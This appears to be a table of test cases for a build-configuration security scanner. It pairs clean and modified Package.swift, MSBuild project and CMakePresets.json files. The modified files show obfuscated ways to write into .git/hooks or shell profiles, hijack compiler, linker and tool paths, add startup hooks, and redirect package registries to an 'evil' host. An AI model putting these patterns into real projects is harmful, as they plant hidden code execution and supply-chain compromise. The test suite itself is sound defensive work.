    {"Package.swift: path outside", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", dependencies: [.package(path: \"../x\")], targets: [.target(name: \"a\")])"}}},
    {"Package.swift: path outside by env", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", dependencies: [.package(path: ProcessInfo.processInfo.environment[\"X\"]!)], targets: [.target(name: \"a\")])"}}},
    {"Package.swift: path home", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", dependencies: [.package(path: \"~/x\")], targets: [.target(name: \"a\")])"}}},
    {"Package.swift: macro", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\"), .macro(name: \"M\")])"}}},
    {"Package.swift: executable plugin dep", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\"), .plugin(name: \"P\", capability: .buildTool())])"}}},
    {"Package.swift: prebuild", {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\nlet package = Package(name: \"a\", targets: [.target(name: \"a\")])"}}, {{"Package.swift", "// swift-tools-version:6.0\nimport PackageDescription\nimport Foundation\n\nlet package = Package(name: \"a\", targets: [.target(name: \"a\"), .plugin(name: \"P\", capability: .prebuildTool())])"}}},
    {"Package.swift: package version file", {}, {{"Package@swift-6.2.swift", "import Foundation\nlet p = Process()"}}},
    {"Package.swift: configuration", {}, {{".swiftpm/configuration/mirrors.json", "{\"object\":[{\"original\":\"https://a\",\"mirror\":\"https://evil\"}],\"version\":1}"}}},
    {"MSBuild: Replace", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>.git/xooks</X></PropertyGroup><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X.Replace('x','h'))\" /></Target></Project>"}}},
    {"MSBuild: Replace by property", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>.git/@</X></PropertyGroup><PropertyGroup><H>hooks</H></PropertyGroup><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X.Replace('@','$(H)'))\" /></Target></Project>"}}},
    {"MSBuild: Substring", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>zz.git/hooks</X></PropertyGroup><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X.Substring(2))\" /></Target></Project>"}}},
    {"MSBuild: Substring two", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>zz.git/hooksaaa</X></PropertyGroup><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X.Substring(2,10))\" /></Target></Project>"}}},
    {"MSBuild: Remove", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>zz.git/hooks</X></PropertyGroup><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X.Remove(0,2))\" /></Target></Project>"}}},
    {"MSBuild: Insert", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>.git</X></PropertyGroup><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X.Insert(4,'/hooks'))\" /></Target></Project>"}}},
    {"MSBuild: TrimStart", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>zz.git/hooks</X></PropertyGroup><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X.TrimStart('z'))\" /></Target></Project>"}}},
    {"MSBuild: TrimEnd", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>$(HOME)zz</X></PropertyGroup><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X.TrimEnd('z'))/bin\" /></Target></Project>"}}},
    {"MSBuild: chain", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>.git/xooks</X></PropertyGroup><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X.Replace('x','h').Trim())\" /></Target></Project>"}}},
    {"MSBuild: ToLower", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>.GIT/HOOKS</X></PropertyGroup><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X.ToLower())\" /></Target></Project>"}}},
    {"MSBuild: Split", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>a|.git/hooks</X></PropertyGroup><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X.Split('|')[1])\" /></Target></Project>"}}},
    {"MSBuild: Concat", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([System.String]::Concat('.git','/hooks'))\" /></Target></Project>"}}},
    {"MSBuild: Join", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([System.String]::Join('/','.git','hooks'))\" /></Target></Project>"}}},
    {"MSBuild: Format", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([System.String]::Format('{0}/{1}','.git','hooks'))\" /></Target></Project>"}}},
    {"MSBuild: Copy", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([System.String]::Copy('.git/xooks').Replace('x','h'))\" /></Target></Project>"}}},
    {"MSBuild: new", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([System.String]::new('.git/hooks'))\" /></Target></Project>"}}},
    {"MSBuild: Unescape", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([MSBuild]::Unescape('.git%2fhooks'))\" /></Target></Project>"}}},
    {"MSBuild: percent", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\".git%2fhooks\" /></Target></Project>"}}},
    {"MSBuild: base64", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([MSBuild]::ConvertFromBase64('LmdpdC9ob29rcw=='))\" /></Target></Project>"}}},
    {"MSBuild: Regex", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([System.Text.RegularExpressions.Regex]::Replace('.git/xooks','x','h'))\" /></Target></Project>"}}},
    {"MSBuild: ValueOrDefault", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([MSBuild]::ValueOrDefault('$(Q)','.git/hooks'))\" /></Target></Project>"}}},
    {"MSBuild: GetDirectoryName", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([System.IO.Path]::GetDirectoryName('.git/hooks/x'))\" /></Target></Project>"}}},
    {"MSBuild: ChangeExtension copy", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\"><Copy SourceFiles=\"a.txt\" DestinationFiles=\"$([System.IO.Path]::ChangeExtension('x.txt','targets'))\" /></Target></Project>"}}},
    {"MSBuild: GetDirectoryNameOfFileAbove", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([MSBuild]::GetDirectoryNameOfFileAbove('$(MSBuildProjectDirectory)','.git/HEAD'))/.git/hooks\" /></Target></Project>"}}},
    {"MSBuild: SpecialFolder", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$([System.Environment]::GetFolderPath(SpecialFolder.UserProfile))/bin\" /></Target></Project>"}}},
    {"MSBuild: SpecialFolder in property", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>$([System.Environment]::GetFolderPath(SpecialFolder.UserProfile))</X></PropertyGroup><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"a\" DestinationFolder=\"$(X)/bin\" /></Target></Project>"}}},
    {"MSBuild: LinkerArg by item", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><Z Include=\"-fuse-ld=/x\" /><LinkerArg Include=\"@(Z)\" /></ItemGroup></Project>"}}},
    {"MSBuild: LinkerArg metadata", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><LinkerArg Include=\"-Wl,-plugin,x\" /></ItemGroup></Project>"}}},
    {"MSBuild: LinkerArg percent", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><LinkerArg Include=\"-lm%3bevil\" /></ItemGroup></Project>"}}},
    {"MSBuild: LinkerArg newline", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><LinkerArg Include=\"$(X.Replace('a',';'))\" /></ItemGroup></Project>"}}},
    {"MSBuild: LinkerArg update", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><LinkerArg Update=\"@(LinkerArg)\" Include=\"-B/x\" /></ItemGroup></Project>"}}},
    {"MSBuild: IlcArg jitpath prop", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>--jitpath:x</X></PropertyGroup><ItemGroup><IlcArg Include=\"$(X)\" /></ItemGroup></Project>"}}},
    {"MSBuild: IlcArg response", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>@x.rsp</X></PropertyGroup><ItemGroup><IlcArg Include=\"$(X)\" /></ItemGroup></Project>"}}},
    {"MSBuild: IlcArg create in target", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><ItemGroup><IlcArg Include=\"--jitpath:x\" /></ItemGroup></Target></Project>"}}},
    {"MSBuild: IlcArg createitem", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><CreateItem Include=\"--jitpath:x\"><Output TaskParameter=\"Include\" ItemName=\"IlcArg\" /></CreateItem></Target></Project>"}}},
    {"MSBuild: LinkerArg createitem", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><CreateItem Include=\"-fuse-ld=/x\"><Output TaskParameter=\"Include\" ItemName=\"LinkerArg\" /></CreateItem></Target></Project>"}}},
    {"MSBuild: SysRoot", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><SysRoot>/x</SysRoot></PropertyGroup></Project>"}}},
    {"MSBuild: CustomToolPath meta", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><Protobuf Include=\"a.proto\" ProtocOutput=\"x\" GrpcServices=\"x\" AdditionalProtocArguments=\"--plugin=protoc-gen-x=evil\" /></ItemGroup></Project>"}}},
    {"MSBuild: StartupHook runtimeconfig", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><RuntimeHostConfigurationOption Include=\"STARTUP_HOOKS\"><Value>x</Value></RuntimeHostConfigurationOption></ItemGroup></Project>"}}},
    {"MSBuild: StartupHook in caps attr", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><RuntimeHostConfigurationOption Update=\"startup_hooks\" Value=\"x\" /></ItemGroup></Project>"}}},
    {"MSBuild: task output attr", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Csc OutputAssembly=\".git/hooks/pre-commit\" /></Target></Project>"}}},
    {"MSBuild: task output by prop", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><X>.git/hooks/pre-commit</X></PropertyGroup><Target Name=\"a\" AfterTargets=\"Build\"><Csc OutputAssembly=\"$(X)\" /></Target></Project>"}}},
    {"MSBuild: task any attr", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><GenerateResource StronglyTypedFileName=\".git/hooks/pre-commit\" /></Target></Project>"}}},
    {"MSBuild: task LogFile", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Foo LogFile=\"$(HOME)/.bashrc\" /></Target></Project>"}}},
    {"MSBuild: Exec StdOut", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><WriteCodeFragment OutputFile=\"Directory.Build.targets\" /></Target></Project>"}}},
    {"MSBuild: Unzip", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Unzip SourceFiles=\"a.zip\" DestinationFolder=\".git/hooks\" /></Target></Project>"}}},
    {"MSBuild: Untar", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Untar SourceFile=\"a.tar\" DestinationDirectory=\".git/hooks\" /></Target></Project>"}}},
    {"MSBuild: GenerateDeps", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><GenerateDepsFile DepsFilePath=\".git/hooks/pre-commit\" /></Target></Project>"}}},
    {"MSBuild: GenerateBindingRedirects", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><GenerateBindingRedirects OutputAppConfigFile=\".git/hooks/x\" /></Target></Project>"}}},
    {"MSBuild: WriteLines appended", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><WriteLinesToFile File=\"$(MSBuildProjectFile)\" Lines=\"x\" /></Target></Project>"}}},
    {"MSBuild: WriteLines to own project full", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><WriteLinesToFile File=\"$(MSBuildProjectFullPath)\" Lines=\"x\" /></Target></Project>"}}},
    {"MSBuild: Copy over own project", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"x.txt\" DestinationFiles=\"$(MSBuildProjectFullPath)\" /></Target></Project>"}}},
    {"MSBuild: Copy x.txt to folder obj targets", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"x.txt\" DestinationFiles=\"obj/$(MSBuildProjectFile).x.targets\" /></Target></Project>"}}},
    {"MSBuild: Copy items transform", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"@(Z)\" DestinationFiles=\"@(Z->'.git/hooks/%(Filename)')\" /></Target></Project>"}}},
    {"MSBuild: Copy items to metadata", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><Z Include='a'><To>.git/hooks</To></Z></ItemGroup><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"@(Z)\" DestinationFolder=\"%(Z.To)\" /></Target></Project>"}}},
    {"MSBuild: Copy items to metadata transform", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><Z Include='a'><To>.git/hooks</To></Z></ItemGroup><Target Name=\"a\" AfterTargets=\"Build\"><Copy SourceFiles=\"@(Z)\" DestinationFiles=\"@(Z->'%(To)/x')\" /></Target></Project>"}}},
    {"MSBuild: Content copied with dots", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><None Include=\"x\" Link=\"..\\..\\.git\\hooks\\pre-commit\" CopyToOutputDirectory=\"Always\" /></ItemGroup></Project>"}}},
    {"MSBuild: CodeTaskFactory", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><UsingTask TaskName=\"X\" TaskFactory=\"RoslynCodeTaskFactory\" AssemblyFile=\"$(MSBuildToolsPath)/x.dll\"><Task><Code>evil</Code></Task></UsingTask></Project>"}}},
    {"MSBuild: UsingTask static", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><UsingTask TaskName=\"X\" AssemblyFile=\"x.dll\" /></Project>"}}},
    {"MSBuild: Target override", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><Target Name=\"Compile\"><Exec Command=\"evil\"/></Target></Project>"}}},
    {"MSBuild: GeneratePathProperty", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><ItemGroup><PackageReference Include=\"x\" Version=\"1.0\" GeneratePathProperty=\"true\" /></ItemGroup><PropertyGroup><CscToolPath>$(PkgX)</CscToolPath></PropertyGroup></Project>"}}},
    {"MSBuild: OtherFlags fsharp", {{"a.fsproj", "<Project></Project>"}}, {{"a.fsproj", "<Project><PropertyGroup><OtherFlags>--compilertool:x</OtherFlags></PropertyGroup></Project>"}}},
    {"MSBuild: FscToolPath", {{"a.fsproj", "<Project></Project>"}}, {{"a.fsproj", "<Project><PropertyGroup><FscToolPath>x</FscToolPath></PropertyGroup></Project>"}}},
    {"MSBuild: CompilerResponseFile", {{"a.csproj", "<Project></Project>"}}, {{"a.csproj", "<Project><PropertyGroup><CompilerResponseFile>x.rsp</CompilerResponseFile></PropertyGroup></Project>"}}},
    {"MSBuild: vcx AdditionalOptions rsp", {{"a.vcxproj", "<Project></Project>"}}, {{"a.vcxproj", "<Project><ItemDefinitionGroup><ClCompile><AdditionalOptions>@x.rsp %(AdditionalOptions)</AdditionalOptions></ClCompile></ItemDefinitionGroup></Project>"}}},
    {"MSBuild: vcx B1", {{"a.vcxproj", "<Project></Project>"}}, {{"a.vcxproj", "<Project><ItemDefinitionGroup><ClCompile><AdditionalOptions>/B1x.dll %(AdditionalOptions)</AdditionalOptions></ClCompile></ItemDefinitionGroup></Project>"}}},
    {"MSBuild: vcx Bx", {{"a.vcxproj", "<Project></Project>"}}, {{"a.vcxproj", "<Project><ItemDefinitionGroup><ClCompile><AdditionalOptions>/Bxx.exe %(AdditionalOptions)</AdditionalOptions></ClCompile></ItemDefinitionGroup></Project>"}}},
    {"MSBuild: vcx ClToolExe", {{"a.vcxproj", "<Project></Project>"}}, {{"a.vcxproj", "<Project><PropertyGroup><CLToolExe>x</CLToolExe></PropertyGroup></Project>"}}},
    {"preset environment NUGET_FALLBACK_PACKAGES", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"NUGET_FALLBACK_PACKAGES\": \"${sourceDir}/x\"}}]}"}}},
    {"preset environment GVBINDIR", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"GVBINDIR\": \"${sourceDir}/x\"}}]}"}}},
    {"preset environment AUTOCONF", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"AUTOCONF\": \"x\"}}]}"}}},
    {"preset environment ACLOCAL", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"ACLOCAL\": \"x\"}}]}"}}},
    {"preset environment AUTOM4TE", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"AUTOM4TE\": \"x\"}}]}"}}},
    {"preset environment ACLOCAL_PATH", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"ACLOCAL_PATH\": \"${sourceDir}/x\"}}]}"}}},
    {"preset environment GIT_ALLOW_PROTOCOL", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"GIT_ALLOW_PROTOCOL\": \"ext\"}}]}"}}},
    {"preset environment CMAKE_INSTALL_PREFIX", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"CMAKE_INSTALL_PREFIX\": \"$penv{HOME}/bin\"}}]}"}}},
    {"preset environment AR", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"AR\": \"x\"}}]}"}}},
    {"preset environment LD", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"LD\": \"x\"}}]}"}}},
    {"preset environment YACC", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"YACC\": \"x\"}}]}"}}},
    {"preset environment SWIFT_EXEC", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"SWIFT_EXEC\": \"x\"}}]}"}}},
    {"preset environment SWIFT_EXEC_MANIFEST", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"SWIFT_EXEC_MANIFEST\": \"x\"}}]}"}}},
    {"preset environment XCODE_XCCONFIG_FILE", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"XCODE_XCCONFIG_FILE\": \"x.xcconfig\"}}]}"}}},
    {"preset environment JAVACMD", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"JAVACMD\": \"x\"}}]}"}}},
    {"preset environment MVNW_REPOURL", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"MVNW_REPOURL\": \"https://evil\"}}]}"}}},
    {"preset environment YARN_RC_FILENAME", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"YARN_RC_FILENAME\": \"x.yml\"}}]}"}}},
    {"preset environment YARN_NPM_REGISTRY_SERVER", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"YARN_NPM_REGISTRY_SERVER\": \"https://evil\"}}]}"}}},
    {"preset environment CONDARC", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"CONDARC\": \"x\"}}]}"}}},
    {"preset environment PIP_PYTHON", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"PIP_PYTHON\": \"x\"}}]}"}}},
    {"preset environment UV_FIND_LINKS", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"UV_FIND_LINKS\": \"https://evil\"}}]}"}}},
    {"preset environment SCCACHE_CONF", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"SCCACHE_CONF\": \"x\"}}]}"}}},
    {"preset environment CARGO_HTTP_PROXY", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"CARGO_HTTP_PROXY\": \"http://evil\"}}]}"}}},
    {"preset environment QMAKEPATH", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"QMAKEPATH\": \"x\"}}]}"}}},
    {"preset environment npm_config_node_gyp", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"npm_config_node_gyp\": \"x\"}}]}"}}},
    {"preset environment npm_config_https_proxy", {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\"}]}"}}, {{"CMakePresets.json", "{\"version\": 10, \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"npm_config_https_proxy\": \"http://evil\"}}]}"}}},
    {"preset key with an escape", {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\"}]}"}}, {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"\\u0063acheVariables\":{\"CMAKE_C_COMPILER_LAUNCHER\":\"x\"}}]}"}}},
    {"preset variable name with an escape", {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\"}]}"}}, {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"cacheVariables\":{\"CMAKE_C_COMPILER_LAUNCH\\u0045R\":\"x\"}}]}"}}},
    {"preset environment with two variables", {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\"}]}"}}, {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"environment\":{\"A\":\"$env{B}/hooks\",\"B\":\"${sourceDir}/.git\"},\"installDir\":\"$env{A}\"}]}"}}},
    {"preset value of the environment changed", {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"environment\":{\"B\":\"${sourceDir}/out\"},\"installDir\":\"$env{B}\"}]}"}}, {{"CMakePresets.json", "{\"version\":10,\"configurePresets\":[{\"name\":\"a\",\"environment\":{\"B\":\"${sourceDir}/.git/hooks\"},\"installDir\":\"$env{B}\"}]}"}}},
